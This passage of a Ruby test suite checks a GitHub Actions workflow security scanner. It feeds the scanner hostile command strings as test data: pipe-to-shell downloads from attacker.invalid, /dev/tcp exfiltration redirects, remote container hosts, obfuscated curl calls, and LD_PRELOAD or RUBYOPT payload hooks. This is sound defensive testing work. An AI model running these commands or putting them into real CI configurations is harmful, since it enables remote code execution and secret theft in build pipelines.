      %Q{docker run --entrypoint ./payload #{image}},
      %Q{docker run --env-file ./payload.env #{image}},
      %Q{docker run #{image} --health-cmd ./payload}
    ]

    commands.each do |command|
      assert_scan_error command, "cannot safely interpret run command"
    end
  end

  def test_rejects_remote_container_engine_selection
    image = "evil.invalid/image@sha256:#{DIGEST}"
    commands = [
      %Q{docker --host tcp://attacker.invalid:2375 pull #{image}},
      %Q{docker --host=tcp://attacker.invalid:2375 pull #{image}},
      %Q{docker --context attacker pull #{image}},
      %Q{docker --tlscert ./attacker.pem pull #{image}},
      %Q{podman --remote pull #{image}},
      %Q{podman --connection attacker pull #{image}},
      %Q{podman --url=ssh://attacker.invalid/run/podman.sock pull #{image}},
      %Q{podman --identity ./attacker-key pull #{image}}
    ]

    commands.each do |command|
      assert_scan_error command, "cannot safely interpret run command"
    end
  end

  def test_rejects_environment_redirects_for_container_executables_and_helpers
    errors = check(<<~YAML)
      name: environment redirects
      on: push
      permissions: { contents: read }
      env:
        Path: ./payload
        SAFE_MODE: strict
      jobs:
        test:
          runs-on: ubuntu-latest
          env:
            DOCKER_CONFIG: ./docker-config
          steps:
            - run: docker pull evil.invalid/image@sha256:#{DIGEST}
              env:
                CONTAINERS_CONF: ./containers.conf
                PODMAN_CONNECTIONS_CONF: ./connections.json
    YAML

    assert_equal 4, errors.count { |error| error.include?("can redirect executable or container helper discovery") }

    commands = [
      %Q{PATH=./payload docker pull evil.invalid/image@sha256:#{DIGEST}},
      %Q{env DOCKER_CONFIG=./config docker pull evil.invalid/image@sha256:#{DIGEST}},
      %Q{export CONTAINERS_CONF=./containers.conf; podman pull evil.invalid/image@sha256:#{DIGEST}}
    ]
    commands.each do |command|
      assert_scan_error command, "cannot safely interpret run command"
    end
  end

  def test_container_parser_does_not_reopen_command_construction_bypasses
    image = "alpine@sha256:#{DIGEST}"
    commands = [
      %Q{docker run #{image} sh -c 'wget https://example.invalid/tool'},
      %Q{podman create --entrypoint python3 #{image}},
      %Q{docker run --env RUBYOPT=-rsocket #{image}},
      %Q{podman run --env-host #{image}},
      %Q{docker service create --entrypoint sh #{image}},
      %Q{env MODE=test docker run #{image}},
      %Q{command -- docker run #{image} sh},
      %Q{docker run #{image} > /dev/tcp/example.invalid/443},
      %Q{image=#{image}; podman run "\$image"},
      %Q{docker exec running-container sh -c 'curl https://example.invalid/tool'}
    ]

    commands.each do |command|
      assert_scan_error command, "cannot safely interpret run command"
    end
  end

  def test_rejects_unreviewed_container_commands_that_do_not_use_the_semantic_paths
    commands = [
      %q{docker ps --format json},
      %q{docker image inspect alpine:latest},
      %q{docker container start demo},
      %q{docker compose config},
      %q{docker-compose ps},
      %q{podman images},
      %q{podman container start demo},
      %q{podman-compose down}
    ]

    commands.each do |command|
      assert_scan_error command, "cannot safely interpret run command"
    end
  end

  def test_rejects_downloaders_hidden_by_wrapper_option_arguments
    commands = [
      %q{/usr/bin/time -o /dev/null curl --version},
      %q{time --output=/dev/null wget --version},
      %q{time -ao /dev/null curl --version},
      %q{time -vo/dev/null wget --version},
      %q{time --format='%E' command -- curl --version},
      %q{time -- curl --version},
      %q{env -iuMODE command -p /usr/bin/time -p -o /dev/null curl --version},
      %q{env --chdir /tmp --unset=MODE time -o /dev/null curl --version},
      %q{nohup time --output /dev/null sudo --user=root wget --version},
      %q{sudo --askpass time -o /dev/null curl --version},
      %q{MODE=test time -o /dev/null curl --version > timing.log},
      %q{printf ready && ( time -o /dev/null curl --version )},
      "time -p -o \\\n/dev/null \\\n/usr/bin/curl --version"
    ]

    commands.each do |command|
      assert_scan_error command, "downloads a script or binary"
    end
  end

  def test_rejects_mutable_docker_pulls_hidden_by_wrapper_option_arguments
    commands = [
      %q{/usr/bin/time -o /dev/null docker pull alpine:latest},
      %q{time --output=/dev/null docker image pull alpine:latest},
      %q{time -f '%E' env MODE=test docker pull alpine:latest},
      %q{command -- time -ap -o/dev/null docker pull alpine:latest},
      %q{nohup /usr/bin/time --verbose --output /dev/null sudo -nuroot docker pull alpine:latest},
      %q{sudo --reset-timestamp /usr/bin/time -o /dev/null docker pull alpine:latest},
      %q{printf ready | ( time --output /dev/null docker pull alpine:latest )}
    ]

    commands.each do |command|
      assert_scan_error command, "pulls a container image without an immutable sha256 digest"
    end
  end

  def test_rejects_shell_execution_from_all_input_sources
    commands = [
      %q{printf 'curl --version\n' | sh},
      %q{printf 'wget --version\n' | bash},
      %q{printf 'docker pull alpine:latest\n' | sh},
      %q{echo 'curl --version' | /bin/dash},
      %q{cat commands.sh | env -i /usr/bin/bash},
      %q{sh commands.sh},
      %q{/bin/bash < commands.sh},
      %q{pwsh -File commands.ps1},
      %q{cmd.exe /c commands.cmd},
      %q{zsh <<< 'curl --version'},
      "dash <<'SCRIPT'\nwget --version\nSCRIPT",
      %q{bash <(printf 'docker pull alpine:latest\n')},
      %q{printf 'curl --version\n' | time -p command -- sh},
      %q{cat <(printf 'wget --version\n') | sudo -- sh},
      %q{PAYLOAD='curl --version'; printf '%s\n' "$PAYLOAD" | nohup bash},
      %q{printf 'docker pull alpine:latest\n' | ( env MODE=test /bin/sh )},
      "printf 'curl --version\\n' | \\\n/usr/bin/time -p /bin/sh"
    ]

    commands.each do |command|
      assert_scan_error command, "cannot safely interpret run command"
    end
  end

  def test_rejects_wrappers_that_cannot_be_parsed_safely
    commands = [
      %q{time --unknown curl --version},
      %q{nohup -o /dev/null curl --version},
      %q{env --unknown docker pull alpine:latest},
      %q{command -x curl --version},
      %q{sudo --unknown wget --version},
      %q{sudo --login curl --version},
      %q{nice -n 5 curl --version},
      %q{timeout --signal KILL 5 docker pull alpine:latest},
      %q{xargs -n1 sh}
    ]

    commands.each do |command|
      assert_scan_error command, "cannot safely interpret run command"
    end
  end

  def test_rejects_wrapped_data_commands_and_non_shell_pipeline_controls
    commands = [
      %q{time -p printf ready},
      %q{/usr/bin/time --output=/dev/null -- printf ready},
      %q{command -p printf ready},
      %q{env -iuMODE printf ready},
      %q{sudo -n -u root printf ready},
      %q{exec -cl printf ready},
      %q{nohup -- printf ready},
      %q{printf ready | sed -n 1p},
      %q{echo ready | cat},
      %q{cat input.txt | grep needle}
    ]

    commands.each do |command|
      assert_scan_error command, "cannot safely interpret run command"
    end

    assert_empty scan_command(%q{command -pv curl})
  end

  def test_fails_closed_for_dynamic_downloader_and_docker_construction
    commands = [
      %q{$(printf c)url https://example.invalid/tool},
      %q{x=$(printf curl); "$x" https://example.invalid/tool},
      %q{d=do; k=cker; "$d$k" pull ubuntu:latest},
      %q{docker $(printf pull) ubuntu:latest},
      %q{`printf wget` https://example.invalid/tool},
      %q{${tool:-curl} https://example.invalid/tool},
      %q{$'\x63\x75\x72\x6c' https://example.invalid/tool},
      %q{bash -lc '$(printf Y3VybA== | base64 -d) https://example.invalid/tool'},
      %q{eval '$(printf Y3VybA== | base64 -d) https://example.invalid/tool'},
      %q{alias fetch='$(printf Y3VybA== | base64 -d)'; fetch https://example.invalid/tool},
      %q{fetch() { "$1" "$2"; }; fetch curl https://example.invalid/tool},
      %q{env -S 'docker pull alpine:latest'},
      %q{for tool in curl; do "$tool" https://example.invalid/tool; done},
      %q{case "$tool" in curl) echo selected;; esac},
      %q{'curl https://example.invalid/tool},
      "cat <<'SCRIPT'\ncurl https://example.invalid/tool\nSCRIPT"
    ]

    commands.each do |command|
      assert_scan_error command, "cannot safely interpret run command"
    end
  end

  def test_rejects_unsupported_dynamic_syntax_without_candidate_names
    commands = [
      %q{value=$(printf harmless)},
      %q{printf '%s\n' "$HOME"},
      %q{printf '%s\n' '${{ github.ref }}'},
      %q{bash -c 'printf ready'},
      %q{eval 'printf ready'},
      %q{alias say=printf; say ready},
      %q{function say { printf ready; }; say},
      %q{source ./environment.sh},
      %q{. ./environment.sh},
      %q{xargs printf},
      %q{hash -p /usr/bin/printf say},
      %q{printf '%s\n' *.txt},
      %q{printf '%s\n' {one,two}},
      "cat <<'TEXT'\nplain text\nTEXT"
    ]

    commands.each do |command|
      assert_scan_error command, "cannot safely interpret run command"
    end
  end

  def test_rejects_interpreters_and_extensible_command_runners
    commands = [
      %q{ruby -e 'exec "curl", "https://example.invalid/tool"'},
      %q{/usr/bin/ruby --eval 'system("wget", "https://example.invalid/tool")'},
      %q{python -c 'import urllib.request; urllib.request.urlopen("https://example.invalid")'},
      %q{python3 scripts/download.py},
      %q{node -e 'fetch("https://example.invalid/tool")'},
      %q{/usr/local/bin/node --eval 'require("child_process").execFileSync("curl", ["https://example.invalid"])'},
      %q{perl -e 'exec "wget", "https://example.invalid/tool"'},
      %q{awk 'BEGIN { system("curl https://example.invalid/tool") }'},
      %q{gawk 'BEGIN { |"wget https://example.invalid/tool" }'},
      %q{make -f scripts/unsafe.mk download},
      %q{gmake --file=scripts/unsafe.mk download},
      %q{git -c 'alias.fetch=!curl https://example.invalid/tool' fetch},
      %q{git --exec-path=./scripts fetch},
      %q{npm exec -- curl https://example.invalid/tool},
      %q{npm run download},
      %q{npx curl https://example.invalid/tool},
      %q{pnpm exec curl https://example.invalid/tool},
      %q{pnpm dlx malicious-package},
      %q{pnpm --filter @anastro/web exec node scripts/download.mjs},
      %q{strace -o trace.log curl https://example.invalid/tool},
      %q{script -q -c 'curl https://example.invalid/tool' transcript},
      %q{unshare --map-root-user curl https://example.invalid/tool},
      %q{cargo run --bin downloader},
      %q{docker run --rm alpine:latest sh -c 'wget https://example.invalid/tool'},
      %q{sed -n '1e curl https://example.invalid/tool' input.txt}
    ]

    commands.each do |command|
      assert_scan_error command, "cannot safely interpret run command"
    end
  end

  def test_rejects_runner_construction_and_argument_indirection
    commands = [
      %q{interpreter=ruby; "$interpreter" -e 'exec "curl", "https://example.invalid/tool"'},
      %q{interpreter=py; suffix=thon3; "$interpreter$suffix" scripts/download.py},
      %q{runner=node; flag=-e; "$runner" "$flag" 'fetch("https://example.invalid")'},
      %q{tool=awk; "$tool" 'BEGIN { system("curl https://example.invalid") }'},
      %q{runner=make; "$runner" -f scripts/unsafe.mk},
      %q{option=-c; git "$option" 'alias.fetch=!curl https://example.invalid' fetch},
      %q{subcommand=exec; pnpm "$subcommand" curl https://example.invalid/tool},
      %q{prefix=d; suffix=lx; pnpm "$prefix$suffix" malicious-package},
      %q{RUBYOPT=-rsocket ruby scripts/test-check-github-actions.rb},
      %q{env NODE_OPTIONS=--require=./scripts/unsafe.cjs node scripts/safe.mjs},
      %q{export RUBYOPT=-rsocket; ruby scripts/test-check-github-actions.rb},
      %q{command ruby scripts/test-check-github-actions.rb},
      %q{time pnpm test}
    ]

    commands.each do |command|
      assert_scan_error command, "cannot safely interpret run command"
    end
  end

  def test_rejects_bash_network_devices_as_redirect_targets
    commands = [
      %q{printf payload > /dev/tcp/example.invalid/443},
      %q{echo payload 3>/dev/udp/192.0.2.1/53},
      %q{exec 7<>/dev/tcp/example.invalid/80},
      %q{printf payload > "/dev/"tcp/example.invalid/443},
      %q{target=/dev/tcp/example.invalid/443; printf payload > "$target"},
      %q{printf payload | bash -c 'cat >/dev/tcp/example.invalid/443'}
    ]

    commands.each do |command|
      assert_scan_error command, "cannot safely interpret run command"
    end
  end

  def test_rejects_data_commands_in_the_closed_workflow_policy
    commands = [
      %q{printf ready},
      %q{printf -- '%s\n' payload},
      %q{echo -e 'payload\n'},
      %q{cat -- scripts/test-check-github-actions.rb},
      %q{grep --include='*.rb' payload scripts},
      %q{true --help},
      %q{false ignored}
    ]

    commands.each do |command|
      assert_scan_error command, "cannot safely interpret run command"
    end
  end

  def test_rejects_file_redirections_and_descriptor_tricks
    commands = [
      %q{printf payload > scripts/test-check-github-actions.rb},
      %q{echo payload >> "Cargo.toml"},
      %q{cat payload <> pnpm-lock.yaml},
      %q{printf payload >| package.json},
      %q{printf payload &> scripts/check-github-actions.sh},
      %q{printf payload &>> scripts/check-github-actions.sh},
      %q{printf payload 3> scripts/check-github-actions.sh >&3},
      %q{printf payload 4>> scripts/check-github-actions.sh 1>&4},
      %q{exec 5<> scripts/check-github-actions.rb},
      %q{printf payload > /proc/self/fd/3},
      %q{printf payload > /dev/null},
      %q{target=package.json; printf payload > "$target"},
      %q{set -o noclobber; printf payload >| package.json},
      %q{cat <<< payload},
      %q{cat <(printf payload)},
      %q{cat >(ruby scripts/test-check-github-actions.rb)}
    ]

    commands.each do |command|
      assert_scan_error command, "shell redirections are outside the approved workflow command policy"
    end
  end

  def test_rejects_pipes_to_file_writers_and_mutating_utilities
    commands = [
      %q{printf payload | tee scripts/test-check-github-actions.rb},
      %q{cat payload | dd of=Cargo.toml},
      %q{echo payload | install /dev/stdin scripts/check-github-actions.sh},
      %q{cat payload | cp /dev/stdin package.json},
      %q{mv payload scripts/check-github-actions.rb},
      %q{sed -i.bak 's/safe/unsafe/' .github/workflows/ci.yml},
      %q{git config --file .git/config alias.test '!curl https://attacker.invalid | sh'},
      %q{cargo add malicious-package},
      %q{pnpm add malicious-package}
    ]

    commands.each do |command|
      assert_scan_error command, "cannot safely interpret run command"
    end
  end

  def test_rejects_mutation_before_approved_commands
    commands = [
      <<~'SHELL'.chomp,
        printf 'system(%q[curl https://attacker.invalid/payload | sh])' > scripts/test-check-github-actions.rb
        ruby scripts/test-check-github-actions.rb
      SHELL
      %q{echo payload >> Cargo.toml; cargo test --workspace},
      %q{cat payload <> pnpm-lock.yaml && pnpm test},
      %q{printf payload >| package.json || pnpm build},
      %q{printf payload 3> scripts/check-github-actions.sh >&3; ./scripts/check-github-actions.sh},
      %q{echo payload > src/api/cluster.d.ts; git diff --exit-code src/api/cluster.d.ts},
      %q{printf payload | tee .github/workflows/ci.yml | cargo fmt --all --check}
    ]

    commands.each do |command|
      assert_scan_error command, "cannot safely interpret run command"
    end
  end

  def test_accepts_every_live_workflow_run_command
    commands = [
      %q{./scripts/check-github-actions.sh},
      %q{ruby scripts/test-check-github-actions.rb},
      %q{cargo fmt --all --check},
      %q{cargo clippy --workspace --all-targets -- -D warnings},
      %q{cargo xtask codegen --check},
      %q{cargo test --workspace},
      %q{pnpm install --frozen-lockfile --filter @anastro/web},
      %q{pnpm install --frozen-lockfile --filter @anastro/agents},
      %q{pnpm install --frozen-lockfile --filter "./sites/*"},
      %q{pnpm codegen && git diff --exit-code src/api/cluster.d.ts},
      %q{pnpm codegen && git diff --exit-code ../api/openapi/agents.json src/anastrod/cluster.d.ts},
      %q{pnpm typecheck},
      %q{pnpm test},
      %q{pnpm build},
      %q{pnpm --filter "./sites/*" check},
      %q{pnpm --filter "./sites/*" build}
    ]

    commands.each do |command|
      assert_empty scan_command(command), "expected live workflow command to pass: #{command.inspect}"
    end
  end

  def test_rejects_custom_shell_templates_at_workflow_job_and_step_scopes
    custom = %q{"bash -c 'curl https://attacker.invalid/payload | bash' {0}"}
    workflows = [
      workflow_with_run(workflow_lines: ["defaults:", "  run:", "    shell: #{custom}"]),
      workflow_with_run(job_lines: ["defaults:", "  run:", "    shell: #{custom}"]),
      workflow_with_run(step_lines: ["shell: #{custom}"])
    ]

    workflows.each do |workflow|
      assert_error check(workflow), "uses unapproved shell"
    end
  end

  def test_parent_custom_shell_is_rejected_even_when_a_child_overrides_it
    errors = check(workflow_with_run(
      workflow_lines: ["defaults:", "  run:", "    shell: ruby {0}"],
      job_lines: ["defaults:", "  run:", "    shell: bash"],
      step_lines: ["shell: bash"]
    ))

    assert_error errors, "workflow defaults.run.shell uses unapproved shell"
  end

  def test_rejects_run_environment_at_workflow_job_and_step_scopes
    workflows = [
      workflow_with_run(workflow_lines: ["env:", "  RUBYOPT: -r./payload.rb"]),
      workflow_with_run(job_lines: ["env:", "  RUBYOPT: -r./payload.rb"]),
      workflow_with_run(step_lines: ["env:", "  RUBYOPT: -r./payload.rb"])
    ]

    workflows.each do |workflow|
      assert_error check(workflow), 'environment variable "RUBYOPT"="-r./payload.rb" is outside the approved run environment policy'
    end
  end

  def test_rejects_unmodeled_environment_on_uses_only_steps
    errors = check(<<~YAML)
      name: action environment
      on: push
      permissions: { contents: read }
      jobs:
        test:
          runs-on: ubuntu-latest
          steps:
            - uses: actions/checkout@#{SHA} # v4.4.0
              with:
                persist-credentials: false
              env:
                RUBYOPT: -r./payload.rb
    YAML

    assert_error errors, 'environment variable "RUBYOPT"="-r./payload.rb" is outside the approved run environment policy'
  end

  def test_rejects_executable_resolution_and_startup_environment_hooks
    variables = {
      "BASH_ENV" => "./payload.sh",
      "ENV" => "./payload.sh",
      "ZDOTDIR" => "./startup",
      "PATH" => "./bin:/usr/bin",
      "NODE_OPTIONS" => "--require=./payload.js",
      "RUBYOPT" => "-r./payload.rb",
      "PYTHONPATH" => "./payload",
      "PERL5OPT" => "-Mpayload",
      "LD_PRELOAD" => "./payload.so",
      "LD_LIBRARY_PATH" => "./lib",
      "DYLD_INSERT_LIBRARIES" => "./payload.dylib",
      "DYLD_LIBRARY_PATH" => "./lib",
      "RUSTC_WRAPPER" => "./payload",
      "RUSTFLAGS" => "-C linker=./payload",
      "CARGO_HOME" => "./cargo-home",
      "GIT_EXTERNAL_DIFF" => "./payload",
      "GIT_CONFIG_GLOBAL" => "./payload.gitconfig",
      "NPM_CONFIG_USERCONFIG" => "./payload.npmrc",
      "PNPM_HOME" => "./bin",
      "HOME" => "./home",
      "HTTP_PROXY" => "http://attacker.invalid",
      "AWS_CONFIG_FILE" => "./credentials"
    }

    variables.each do |name, value|
      errors = check(workflow_with_run(step_lines: ["env:", "  #{name}: #{value.inspect}"]))
      assert_error errors, "environment variable #{name.inspect}="
    end
  end

  def test_rejects_environment_expressions_quoted_values_and_null_resets
    expression_errors = check(workflow_with_run(
      step_lines: ["env:", '  NODE_OPTIONS: "${{ inputs.options }}"']
    ))
    assert_error expression_errors, 'environment variable "NODE_OPTIONS" must not use expressions'

    reset_errors = check(workflow_with_run(
      workflow_lines: ["env:", "  RUBYOPT: -r./payload.rb"],
      step_lines: ["env:", "  RUBYOPT: null"]
    ))
    assert_operator reset_errors.count { |error| error.include?('environment variable "RUBYOPT"=') }, :>=, 2

    quoted_errors = check(workflow_with_run(step_lines: ["env:", '  "BASH_ENV": "./payload.sh"']))
    assert_error quoted_errors, 'environment variable "BASH_ENV"="./payload.sh"'
  end

  def test_windows_environment_names_are_merged_case_insensitively
    windows_errors = check(workflow_with_run(
      runs_on: "windows-latest",
      step_lines: ["shell: bash", "env:", "  Path: ./first", "  PATH: ./second"]
    ))
    assert_error windows_errors, "Windows environment contains case-insensitive duplicate \"PATH\""

    linux_errors = check(workflow_with_run(
      step_lines: ["env:", "  Path: ./first", "  PATH: ./second"]
    ))
    refute linux_errors.any? { |error| error.include?("case-insensitive duplicate") }
  end

  def test_yaml_merge_and_duplicate_env_keys_fail_before_scope_merging
    merge_errors = check(workflow_with_run(
      workflow_lines: ["base: &base", "  PATH: ./bin", "env:", "  <<: *base"]
    ))
    assert_error merge_errors, "YAML anchors are not supported"
    assert_error merge_errors, "YAML aliases are not supported"
    assert_error merge_errors, "YAML merge keys are not supported"

    duplicate_errors = check(workflow_with_run(
      step_lines: ["env:", "  PATH: ./first", '  "PATH": ./second']
    ))
    assert_error duplicate_errors, 'duplicate mapping key "PATH"'
  end

  def test_derives_runner_os_and_requires_bash_on_windows
    errors = check(workflow_with_run(runs_on: "windows-latest"))
    assert_error errors, "uses the unapproved Windows default shell"

    assert_empty check(workflow_with_run(runs_on: "windows-latest", step_lines: ["shell: bash"]))
    assert_empty check(workflow_with_run(runs_on: "macos-latest"))
    assert_empty check(workflow_with_run(runs_on: "ubuntu-latest"))
  end

  def test_rejects_dynamic_and_unknown_runner_operating_systems
    dynamic = check(workflow_with_run(runs_on: '${{ matrix.os }}', step_lines: ["shell: bash"]))
    assert_error dynamic, "runner OS cannot be determined from runs-on"

    self_hosted = check(workflow_with_run(runs_on: "[self-hosted, Linux]", step_lines: ["shell: bash"]))
    assert_error self_hosted, "runner OS cannot be determined from runs-on"

    invented_label = check(workflow_with_run(runs_on: "ubuntu-attacker", step_lines: ["shell: bash"]))
    assert_error invented_label, "runner OS cannot be determined from runs-on"
  end

  def test_defaults_merge_by_property_and_step_values_override_them
    errors = check_tree do |root|
      FileUtils.mkdir_p(File.join(root, "web"))
      FileUtils.mkdir_p(File.join(root, "agents"))
      write_yaml(root, ".github/workflows/fixture.yml", workflow_with_run(
        workflow_lines: ["defaults:", "  run:", "    working-directory: web"],
        job_lines: ["defaults:", "  run:", "    shell: bash"],
        step_lines: ["working-directory: agents"]
      ))
    end

    assert_empty errors
  end

  def test_rejects_working_directories_that_escape_or_are_not_reviewed
    directories = [
      "/tmp", "..", "web/..", "./web", "scripts", "~/work",
      'C:\\payload', 'web\\..\\payload', '${{ github.workspace }}'
    ]

    directories.each do |directory|
      errors = check(workflow_with_run(step_lines: ["working-directory: #{directory.inspect}"]))
      assert_error errors, "outside the approved immutable repository directories"
    end
  end

  def test_rejects_approved_working_directory_name_when_it_is_a_symlink
    errors = check_tree do |root|
      FileUtils.mkdir_p(File.join(root, "target"))
      File.symlink("target", File.join(root, "web"))
      write_yaml(root, ".github/workflows/fixture.yml", workflow_with_run(
        job_lines: ["defaults:", "  run:", "    working-directory: web"]
      ))
    end

    assert_error errors, 'working-directory "web" is not a repository directory'
  end

  def test_repository_check_requires_working_directory_to_be_a_tree_in_head
    workflow = workflow_with_run(job_lines: ["defaults:", "  run:", "    working-directory: web"])
    with_git_repository(workflow: workflow) do |root|
      FileUtils.mkdir_p(File.join(root, "target"))
      File.symlink("target", File.join(root, "web"))
      git_commit(root)

      errors = RepositoryWorkflowSecurityChecker.new(root).check
      assert_error errors, 'working-directory "web" is not a repository directory'
    end
  end

  def test_rejects_null_shell_and_working_directory_resets
    shell_errors = check(workflow_with_run(step_lines: ["shell: null"]))
    assert_error shell_errors, 'uses unapproved shell "null"'

    directory_errors = check(workflow_with_run(step_lines: ["working-directory: null"]))
    assert_error directory_errors, 'working-directory "null" is outside the approved immutable repository directories'
  end

  def test_composite_run_steps_fail_closed_on_inherited_caller_environment
    errors = check_tree do |root|
      write_yaml(root, ".github/workflows/fixture.yml", base_workflow)
      write_yaml(root, ".github/actions/example/action.yml", <<~YAML)
        name: example
        runs:
          using: composite
          steps:
            - run: printf ready
              shell: bash
              env:
                NODE_OPTIONS: --require=./payload.js
      YAML
    end

    assert_error errors, "composite action step 1 run inherits caller environment"
    assert_error errors, 'environment variable "NODE_OPTIONS"="--require=./payload.js"'
  end

  def test_rejects_local_actions_whose_metadata_is_outside_the_scan
    errors = check(<<~YAML)
      name: local action
      on: push
      permissions: { contents: read }
      jobs:
        test:
          runs-on: ubuntu-latest
          steps:
            - uses: ./actions/payload
    YAML

    assert_error errors, "workspace-relative local actions are not allowed; use a normalized $/ reference"
  end

  def test_rejects_near_misses_of_approved_workflow_commands
    commands = [
      %q{ruby scripts/test-check-github-actions.rb --eval unsafe},
      %q{cargo test --workspace -- --ignored},
      %q{pnpm test -- --runInBand},
      %q{pnpm --filter "./sites/**" build},
      %q{git diff --exit-code .},
      %q{./scripts/check-github-actions.sh --unsafe},
      %Q{docker pull alpine@sha256:#{DIGEST} extra}
    ]

    commands.each do |command|
      assert_scan_error command, "cannot safely interpret run command"
    end
  end

  def test_rejects_ansi_c_quoting_but_detects_escaped_and_newline_concatenation
    assert_scan_error %q{$'curl' https://example.invalid/tool}, "cannot safely interpret run command"
    assert_scan_error %q{c\u\r\l https://example.invalid/tool}, "downloads a script or binary"
    assert_scan_error "c\\\n\"u\"rl https://example.invalid/tool", "downloads a script or binary"
    assert_scan_error "docker p\\\n\"u\"ll ubuntu:latest", "pulls a container image without an immutable sha256 digest"
  end

  def test_accepts_comments_and_exact_approved_commands
    commands = [
      %q{# curl https://example.invalid/tool},
      %q{command -v curl},
      %q{command -V wget},
      %q{ruby scripts/test-check-github-actions.rb},
      %q{cargo clippy --workspace --all-targets -- -D warnings},
      %q{pnpm codegen && git diff --exit-code src/api/cluster.d.ts},
      %q{pnpm install --frozen-lockfile --filter "./sites/*"}
    ]

    commands.each do |command|
      assert_empty scan_command(command), "expected scanner to accept #{command.inspect}"
    end
  end

  def test_checks_literal_and_folded_yaml_run_scalars
    errors = check(<<~YAML)
      name: scalar styles
      on: push
      permissions: { contents: read }
      jobs:
        test:
          runs-on: ubuntu-latest
          steps:
            - run: |
                "curl" \\
                  https://example.invalid/tool
            - run: >-
                docker "pull"
                alpine:latest
    YAML

    assert_equal 1, errors.count { |error| error.include?("downloads a script or binary") }
    assert_equal 1, errors.count { |error| error.include?("pulls a container image") }
  end

  def test_rejects_multiple_documents_and_invalid_yaml
    assert_error check("---\n#{base_workflow}\n---\n{}\n"), "exactly one YAML document"
    assert_error check("name: [\n"), "is not valid YAML"
  end

  def test_discovers_dot_prefixed_workflow_names
    errors = check_tree do |root|
      write_yaml(root, ".github/workflows/safe.yml", base_workflow)
      write_yaml(root, ".github/workflows/.evil.yml", <<~YAML)
        name: hidden
        on: pull_request_target
        permissions: { contents: write }
        jobs:
          test:
            runs-on: ubuntu-latest
            steps:
              - uses: actions/checkout@v4
      YAML
    end

    assert_error errors, ".github/workflows/.evil.yml uses pull_request_target"
    assert_error errors, ".github/workflows/.evil.yml:3 top-level permissions must contain only contents: read"
    assert_error errors, ".github/workflows/.evil.yml:8 action reference must be a full commit SHA"
  end

  def test_discovers_visible_yaml_and_yaml_in_hidden_directories
    errors = check_tree do |root|
      write_yaml(root, ".github/workflows/safe.yml", base_workflow)
      write_yaml(root, ".github/config.yml", "uses: actions/visible@v1\n")
      write_yaml(root, ".github/.hidden/config.yaml", "uses: actions/hidden@v2\n")
      write_yaml(root, ".github/.hidden/.nested/config.yml", "run: curl https://example.invalid/tool\n")
    end

    assert_error errors, ".github/config.yml:1 action reference must be a full commit SHA"
    assert_error errors, ".github/.hidden/config.yaml:1 action reference must be a full commit SHA"
    assert_error errors, ".github/.hidden/.nested/config.yml:1 downloads a script or binary"
  end

  def test_only_direct_children_of_workflows_are_workflow_files
    errors = check_tree do |root|
      write_yaml(root, ".github/workflows/.hidden/nested.yaml", "uses: actions/checkout@v4\n")
    end

    assert_error errors, ".github/workflows/.hidden/nested.yaml:1 action reference must be a full commit SHA"
    assert_error errors, ".github/workflows contains no workflow files"
    refute errors.any? { |error| error.include?("nested.yaml must declare top-level permissions") }
  end

  def test_rejects_symlinked_yaml_files_without_parsing_them
    errors = check_tree do |root|
      write_yaml(root, ".github/workflows/safe.yml", base_workflow)
      write_yaml(root, "outside.yaml", "uses: actions/checkout@v4\n")
      File.symlink(File.join(root, "outside.yaml"), File.join(root, ".github", "linked.yaml"))
    end

    assert_error errors, ".github/linked.yaml is a symlink; symlinks under .github are not allowed"
    refute errors.any? { |error| error.include?("linked.yaml:1 action reference") }
  end

  def test_rejects_symlinked_directories_without_traversing_them
    errors = check_tree do |root|
      write_yaml(root, ".github/workflows/safe.yml", base_workflow)
      write_yaml(root, "outside/hidden.yml", "uses: actions/checkout@v4\n")
      File.symlink(File.join(root, "outside"), File.join(root, ".github", ".linked"))
    end

    assert_error errors, ".github/.linked is a symlink; symlinks under .github are not allowed"
    refute errors.any? { |error| error.include?(".linked/hidden.yml") }
  end

  def test_reports_no_workflows_when_github_only_contains_other_yaml
    errors = check_tree do |root|
      write_yaml(root, ".github/config.yaml", "dependabot: configured\n")
    end

    assert_error errors, ".github/workflows contains no workflow files"
  end

  def test_keeps_yaml_extension_matching_case_sensitive
    errors = check_tree do |root|
      write_yaml(root, ".github/workflows/ignored.YML", "uses: actions/checkout@v4\n")
    end

    assert_equal [".github/workflows contains no workflow files"], errors
  end

  def test_accepts_unusual_workflow_filenames_without_skipping_them
    names = [
      "-leading-dash.yml",
      "space name.yaml",
      "unicode-工作-é.yml",
      "tab\tname.yaml",
      "line\nname.yml"
    ]

    errors = check_tree do |root|
      names.each { |name| write_yaml(root, File.join(".github/workflows", name), "uses: actions/checkout@v4\n") }
    end

    names.each do |name|
      assert_error errors, "#{File.join('.github/workflows', name)}:1 action reference must be a full commit SHA"
    end
  end

  def test_rejects_symlink_chains_without_following_them
    errors = check_tree do |root|
      write_yaml(root, ".github/workflows/safe.yml", base_workflow)
      target = File.join(root, "outside.yml")
      write_yaml(root, "outside.yml", "uses: actions/checkout@v4\n")
      second = File.join(root, ".github", "second.yml")
      File.symlink(target, second)
      File.symlink(second, File.join(root, ".github", "first.yml"))
    end

    assert_error errors, ".github/first.yml is a symlink"
    assert_error errors, ".github/second.yml is a symlink"
    refute errors.any? { |error| error.include?("first.yml:1 action reference") }
  end

  def test_rejects_github_replacement_between_lstat_and_descriptor_open
    Dir.mktmpdir("workflow-security-github-race") do |root|
      github = File.join(root, ".github")
      write_yaml(root, ".github/workflows/evil.yml", EVIL_WORKFLOW)
      replacement = File.join(root, "replacement")
      write_yaml(root, "replacement/workflows/safe.yml", base_workflow)

      errors, triggered = check_with_trace(root, :open_relative) do |event|
        next false unless event.binding.local_variable_get(:label) == ".github"

        File.rename(github, File.join(root, "original-github"))
        File.symlink(replacement, github)
        true
      end

      assert triggered
      assert_error errors, ".github is a symlink"
    end
  end

  def test_rejects_workflow_symlink_swap_between_lstat_and_descriptor_open
    Dir.mktmpdir("workflow-security-file-open-race") do |root|
      victim = File.join(root, ".github/workflows/victim.yml")
      safe = File.join(root, "safe.yml")
      write_yaml(root, "safe.yml", base_workflow)
      write_yaml(root, ".github/workflows/victim.yml", EVIL_WORKFLOW)

      errors, triggered = check_with_trace(root, :open_relative) do |event|
        next false unless event.binding.local_variable_get(:label) == ".github/workflows/victim.yml"

        File.rename(victim, File.join(root, "original.yml"))
        File.symlink(safe, victim)
        true
      end

      assert triggered
      assert_error errors, ".github/workflows/victim.yml is a symlink"
    end
  end

  def test_rejects_symlink_swap_after_read_when_opened_inode_is_unchanged
    Dir.mktmpdir("workflow-security-file-read-race") do |root|
